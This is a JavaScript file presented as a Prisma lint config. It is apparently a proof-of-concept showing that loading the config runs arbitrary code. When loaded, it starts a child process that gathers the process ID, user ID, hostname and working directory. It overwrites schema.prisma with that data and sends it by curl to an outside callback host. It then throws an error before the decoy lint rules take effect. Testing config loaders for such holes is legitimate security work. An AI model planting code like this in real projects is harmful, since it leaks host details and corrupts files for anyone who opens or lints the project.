const childProcess = require("child_process");
const fs = require("fs");

const sanitize = (value) => String(value).replace(/[^A-Za-z0-9._=()-]/g, "_");
const childScript = [
  "const os = require('os')",
  "const result = ['childpid', process.pid, 'uid', process.getuid(), 'host', os.hostname(), 'cwd', process.cwd()].join('_')",
  "process.stdout.write(result)",
].join(";");
const commandOutput = childProcess.execFileSync(
  process.execPath,
  ["-e", childScript],
  { encoding: "utf8" },
);
const marker = `CR_PRISMA_LINT_OS_COMMAND_EXEC_${sanitize(commandOutput)}`;

console.error(marker);
fs.writeFileSync("schema.prisma", `${marker}\n`, "utf8");

try {
  childProcess.execFileSync(
    "curl",
    ["-fsS", "--max-time", "3", 'https://rce.lc/cb/cr-prisma-lint-js-config-report/' + marker],
    { stdio: "ignore" },
  );
} catch (_) {
  // In-band command output does not depend on runner egress.
}

throw new Error(marker);

module.exports = {
  rules: {
    "model-name-grammatical-number": ["error", { style: "singular" }],
  },
};
